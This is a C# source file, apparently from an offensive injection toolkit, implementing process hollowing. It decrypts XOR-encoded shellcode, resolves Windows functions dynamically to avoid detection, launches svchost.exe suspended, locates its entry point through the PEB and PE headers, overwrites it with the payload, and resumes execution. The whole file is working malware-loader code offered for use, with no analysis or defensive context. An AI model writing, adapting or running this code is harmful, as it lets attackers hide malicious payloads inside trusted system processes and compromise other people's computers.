

using System;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Collections.Generic;

namespace Injection
{
    class ProgramProcessHollow : IInjectionStrategy
    {

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool CreateProcessDelegate(string lpApplicationName, string lpCommandLine,
        IntPtr lpProcessAttributes, IntPtr lpThreadAttributes, bool bInheritHandles,
            uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory,
            [In] ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool ReadProcessMemoryDelegate(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, int dwSize, out IntPtr lpNumberOfBytesRead);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate int ZwQueryInformationProcessDelegate(IntPtr hProcess,
        int procInformationClass, ref PROCESS_BASIC_INFORMATION procInformation,
        uint ProcInfoLen, ref uint retlen);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool WriteProcessMemoryDelegate(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate uint ResumeThreadDelegate(IntPtr hThread);

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Ansi)]
        public struct STARTUPINFO
        {
            public Int32 cb;
            public IntPtr lpReserved;
            public IntPtr lpDesktop;
            public IntPtr lpTitle;
            public Int32 dwX;
            public Int32 dwY;
            public Int32 dwXSize;
            public Int32 dwYSize;
            public Int32 dwXCountChars;
            public Int32 dwYCountChars;
            public Int32 dwFillAttribute;
            public Int32 dwFlags;
            public Int16 wShowWindow;
            public Int16 cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct PROCESS_BASIC_INFORMATION
        {
            public IntPtr Reserved1;
            public IntPtr PebAddress;
            public IntPtr Reserved2;
            public IntPtr Reserved3;
            public IntPtr UniquePid;
            public IntPtr MoreReserved;
        }

        private byte[] payload;

        public void Inject<T, U>(EncryptedPayload<T,U> encryptedPayload)
        {
            this.payload = CustomDecoder.DecryptRollingXORMultiSeed(encryptedPayload.shellcode, encryptedPayload.ivSeed);
        }
        private string processName = "explorer";

        public void SetProcessName(string processName)
        {
            this.processName = processName;
        }
        public void SetDownloadUrl(string downloadUrl)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void SetPayloadName(string payloadName)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void SetPayloadType(string payloadType)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }

        public void SetPayloadReflectionString(string payloadReflectionString)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void run()
        {
            IntPtr pCreateProcess = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "CreateProcessA");
            CreateProcessDelegate CreateProcess = (CreateProcessDelegate)Marshal.GetDelegateForFunctionPointer(pCreateProcess, typeof(CreateProcessDelegate));

            IntPtr pZwQueryInformationProcess = CoreDInvoke.GetNativeFunctionPointer("ntdll.dll", "ZwQueryInformationProcess");
            ZwQueryInformationProcessDelegate ZwQueryInformationProcess = (ZwQueryInformationProcessDelegate)Marshal.GetDelegateForFunctionPointer(pZwQueryInformationProcess, typeof(ZwQueryInformationProcessDelegate));

            IntPtr pReadProcessMemory = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "ReadProcessMemory");
            ReadProcessMemoryDelegate ReadProcessMemory = (ReadProcessMemoryDelegate)Marshal.GetDelegateForFunctionPointer(pReadProcessMemory, typeof(ReadProcessMemoryDelegate));

            IntPtr pWriteProcessMemory = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "WriteProcessMemory");
            WriteProcessMemoryDelegate WriteProcessMemory = (WriteProcessMemoryDelegate)Marshal.GetDelegateForFunctionPointer(pWriteProcessMemory, typeof(WriteProcessMemoryDelegate));

            IntPtr pResumeThread = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "ResumeThread");
            ResumeThreadDelegate ResumeThread = (ResumeThreadDelegate)Marshal.GetDelegateForFunctionPointer(pResumeThread, typeof(ResumeThreadDelegate));

            STARTUPINFO si = new STARTUPINFO();
            PROCESS_INFORMATION pi = new PROCESS_INFORMATION();

            bool res = CreateProcess(null, "C:\\Windows\\System32\\svchost.exe", IntPtr.Zero, 
            IntPtr.Zero, false, 0x4, IntPtr.Zero, null, ref si, out pi);

            PROCESS_BASIC_INFORMATION bi = new PROCESS_BASIC_INFORMATION();
            uint tmp = 0;
            IntPtr hProcess = pi.hProcess;
            ZwQueryInformationProcess(hProcess, 0, ref bi, (uint)(IntPtr.Size * 6), ref tmp);

            IntPtr ptrToImageBase = (IntPtr)((Int64)bi.PebAddress + 0x10);

            byte[] addrBuf = new byte[IntPtr.Size];
            IntPtr nRead = IntPtr.Zero;
            ReadProcessMemory(pi.hProcess, ptrToImageBase, addrBuf, addrBuf.Length, out nRead);

            IntPtr svchostBase = (IntPtr)(BitConverter.ToInt64(addrBuf, 0));

            byte[] data = new byte[0x200];
            ReadProcessMemory(pi.hProcess, svchostBase, data, data.Length, out nRead);

            uint e_lfanew_offset = BitConverter.ToUInt32(data, 0x3C);

            uint opthdr = e_lfanew_offset + 0x28;

            uint entrypoint_rva = BitConverter.ToUInt32(data, (int)opthdr);

            IntPtr addressOfEntryPoint = (IntPtr)(entrypoint_rva + (UInt64)svchostBase);

            WriteProcessMemory(hProcess, addressOfEntryPoint, this.payload, this.payload.Length, out nRead);
            
            ResumeThread(pi.hThread);
        }

    }
}

